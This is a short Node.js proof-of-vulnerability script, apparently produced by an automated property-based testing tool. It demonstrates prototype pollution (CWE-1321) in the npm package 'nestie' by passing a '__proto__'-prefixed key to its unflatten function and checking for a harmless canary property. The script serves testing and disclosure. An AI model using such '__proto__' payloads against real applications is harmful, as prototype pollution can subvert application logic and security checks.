// Deterministic PoV (PBT backend) for CWE-1321 — key='__proto__', proto_pollution_unflatten.
// Rendered from the shrunk witness; no LLM, no random seed. Run: node pov.js
const mod = require("nestie");
const target = mod;
try { target({ ["__proto__._dt_pov_canary"]: true }); } catch (e) {}
if (({})._dt_pov_canary === true) console.log("DELTATAINT_TRIGGERED");
else console.log("no_trigger");
